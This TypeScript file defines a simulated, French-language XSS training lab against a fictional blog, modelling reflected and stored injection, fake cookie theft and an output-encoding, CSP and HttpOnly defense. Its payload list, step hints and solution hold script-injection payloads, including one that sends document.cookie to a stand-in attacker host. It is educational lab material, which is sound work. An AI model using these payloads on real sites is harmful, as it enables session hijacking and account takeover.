import type { Block, Effect, HttpRequest, HttpResponse, LabDefinition, Page, TargetState } from "../engine/types";

const HOST = "blog.hackinx.lab";
const FAKE_COOKIE = "session=eyJ1c2VyIjoiYWRtaW4ifQ.9f2c7a";

type Comment = { author: string; text: string; injected: boolean };

const DEFAULT_COMMENTS: Comment[] = [
  { author: "Léa", text: "Super article, merci !", injected: false },
  { author: "Tom", text: "Vivement la suite.", injected: false },
];

const hasScript = (s: string) => /<script\b|onerror=|onload=|<img[^>]+src/i.test(s);
const stealsCookie = (s: string) => /document\.cookie|cookie/i.test(s);

/** Encodage HTML (ce que ferait une appli corrigée). */
const encode = (s: string) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");

function page(comments: Comment[], state: TargetState, reflected?: string): Page {
  const defended = state.defenses.includes("output-encoding");
  const blocks: Block[] = [
    { type: "hero", title: "Journal de Céleste", subtitle: "Laissez un commentaire ci-dessous." },
  ];

  if (reflected !== undefined) {
    blocks.push({ type: "heading", text: `Résultats pour « ${defended ? encode(reflected) : reflected} »` });
    if (!defended && hasScript(reflected)) {
      blocks.push(popupFor(reflected));
    }
  }

  blocks.push({ type: "heading", text: "Commentaires" });
  blocks.push({
    type: "comments",
    items: comments.map((c) => ({ author: c.author, injected: c.injected && !defended, text: defended ? encode(c.text) : c.injected ? "⟨script injecté exécuté⟩" : c.text })),
  });

  // Pop-up pour le dernier commentaire injecté (XSS stocké)
  const lastInjected = [...comments].reverse().find((c) => c.injected);
  if (!defended && lastInjected) blocks.push(popupFor(lastInjected.text));

  blocks.push({
    type: "form",
    action: "/comment",
    method: "POST",
    fields: [
      { name: "author", label: "Nom", placeholder: "Votre nom" },
      { name: "text", label: "Commentaire", type: "textarea" },
    ],
    submit: "Publier",
  });

  return { title: "Journal de Céleste", theme: "blog", brand: "Journal de Céleste", blocks };
}

function popupFor(payload: string): Block {
  if (stealsCookie(payload)) {
    return { type: "popup", title: "⚠ Script exécuté — cookie exfiltré (simulé)", text: `document.cookie → ${FAKE_COOKIE}` };
  }
  return { type: "popup", title: "⚠ XSS exécuté (simulé)", text: "alert('XSS')" };
}

function server(req: HttpRequest, state: TargetState): HttpResponse {
  const stored = (state.data.comments as Comment[]) ?? DEFAULT_COMMENTS;

  if (req.path === "/search") {
    const q = req.query.q ?? "";
    const effects: Effect[] = [];
    if (hasScript(q) && !state.defenses.includes("output-encoding")) {
      effects.push({ type: "flag", id: "xss:reflected" });
      if (stealsCookie(q)) effects.push({ type: "flag", id: "xss:cookie" }, cookieLoot());
    } else if (hasScript(q)) {
      effects.push({ type: "flag", id: "defended" });
    }
    return { status: 200, page: page(stored, state, q), showInBrowser: true, effects };
  }

  if (req.path === "/comment" && req.method === "POST") {
    const author = req.body.author || "anonyme";
    const text = req.body.text || "";
    const injected = hasScript(text);
    const next = [...stored, { author, text, injected }];
    const effects: Effect[] = [{ type: "data", patch: { comments: next } }];
    if (injected && !state.defenses.includes("output-encoding")) {
      effects.push({ type: "flag", id: "xss:stored" });
      if (stealsCookie(text)) effects.push({ type: "flag", id: "xss:cookie" }, cookieLoot());
    } else if (injected) {
      effects.push({ type: "flag", id: "defended" });
    }
    return { status: 200, page: page(next, state), showInBrowser: true, effects };
  }

  return { status: 200, page: page(stored, state), showInBrowser: true };
}

function cookieLoot(): Effect {
  return { type: "loot", item: { id: "xss-cookie", title: "Cookie de session exfiltré (simulé)", kind: "secret", text: FAKE_COOKIE } };
}

export const xssLab: LabDefinition = {
  slug: "xss",
  title: "Cross-Site Scripting (XSS)",
  category: "Web",
  difficulty: "Débutant",
  duration: 20,
  summary: "Injectez du JavaScript dans une recherche (réfléchi) puis dans un commentaire (stocké), simulez le vol de cookie, et neutralisez le tout par l'encodage de sortie et une CSP.",
  tags: ["XSS", "OWASP A03", "CSP", "HttpOnly"],
  owasp: "A03:2021",
  cwe: "CWE-79",
  briefing: {
    context: "Le blog « Journal de Céleste » affiche une barre de recherche et des commentaires, sans échapper le contenu fourni par les visiteurs.",
    mission: "Déclencher un XSS réfléchi via /search, puis un XSS stocké via un commentaire, simuler le vol de cookie, et activer l'encodage de sortie en défense.",
    target: `http://${HOST}/`,
    tools: ["curl", "open", "defense"],
  },
  startUrl: `http://${HOST}/`,
  webHosts: [HOST],
  panels: ["browser", "serverlog"],
  commands: ["curl", "open"],
  serverLogTitle: "access.log",
  server,
  initialData: { comments: DEFAULT_COMMENTS, browserCookie: FAKE_COOKIE },
  files: {
    "payloads.txt": [
      "Charges utiles pédagogiques (agissent sur la cible SIMULÉE) :",
      "  <script>alert('XSS')</script>",
      "  <script>new Image().src='//attaquant/?c='+document.cookie</script>",
      "",
      "Réfléchi :  open \"http://blog.hackinx.lab/search?q=<script>alert('XSS')</script>\"",
      "Stocké  :  curl -d \"author=moi&text=<script>alert('XSS')</script>\" http://blog.hackinx.lab/comment",
    ].join("\n"),
  },
  steps: [
    { flag: "xss:reflected", title: "XSS réfléchi via la recherche", detail: "Injecter un script dans q.", hint: `open "http://${HOST}/search?q=<script>alert('XSS')</script>"` },
    { flag: "xss:stored", title: "XSS stocké via un commentaire", detail: "Publier un commentaire contenant un script.", hint: `curl -d "author=moi&text=<script>alert('XSS')</script>" http://${HOST}/comment` },
    { flag: "xss:cookie", title: "Simuler le vol de cookie", detail: "Charge utile lisant document.cookie.", hint: "Utilisez une charge qui référence document.cookie.", command: `curl -d "author=moi&text=<script>new Image().src=document.cookie</script>" http://${HOST}/comment` },
    { flag: "defended", title: "Neutraliser par l'encodage de sortie", detail: "Les scripts s'affichent alors comme texte.", hint: "defense on output-encoding, puis rejouez une charge → inerte.", defense: true },
  ],
  defenses: [
    {
      id: "output-encoding",
      title: "Encodage de sortie + CSP + HttpOnly",
      description: "Encoder les données selon le contexte d'affichage, poser une Content-Security-Policy stricte et marquer les cookies HttpOnly (inaccessibles au JS).",
      snippet: {
        lang: "js",
        code: `// Encodage contextuel à l'affichage
res.send(escapeHtml(userInput));

// En-têtes
Content-Security-Policy: default-src 'self'
Set-Cookie: session=…; HttpOnly; Secure; SameSite=Lax`,
      },
    },
  ],
  explanation: {
    how: [
      "L'application insère des données utilisateur dans le HTML sans les encoder.",
      "Un <script> fourni par l'attaquant s'exécute alors dans le navigateur des visiteurs.",
      "Réfléchi : via un paramètre renvoyé tel quel. Stocké : enregistré puis servi à tous.",
    ],
    impact: ["Vol de session (si le cookie est lisible), hameçonnage, défiguration, actions au nom de la victime."],
    remediation: [
      "Encoder la sortie selon le contexte (HTML, attribut, JS, URL).",
      "Content-Security-Policy stricte pour limiter l'exécution de scripts.",
      "Cookies HttpOnly + Secure + SameSite ; validation des entrées.",
    ],
    references: [
      { label: "OWASP — Cross Site Scripting", url: "https://owasp.org/www-community/attacks/xss/" },
      { label: "CWE-79 — XSS", url: "https://cwe.mitre.org/data/definitions/79.html" },
    ],
  },
  motd: [`HACKINX — lab « XSS ». Blog sur ${HOST}.`, "Astuce : « cat payloads.txt » liste des charges prêtes à l'emploi."],
  quiz: "web",
  solution: [
    `open "http://${HOST}/search?q=<script>alert('XSS')</script>"`,
    `curl -d "author=moi&text=<script>new Image().src=document.cookie</script>" http://${HOST}/comment`,
    "defense on output-encoding",
    `curl -d "author=moi&text=<script>alert('XSS')</script>" http://${HOST}/comment`,
  ],
};
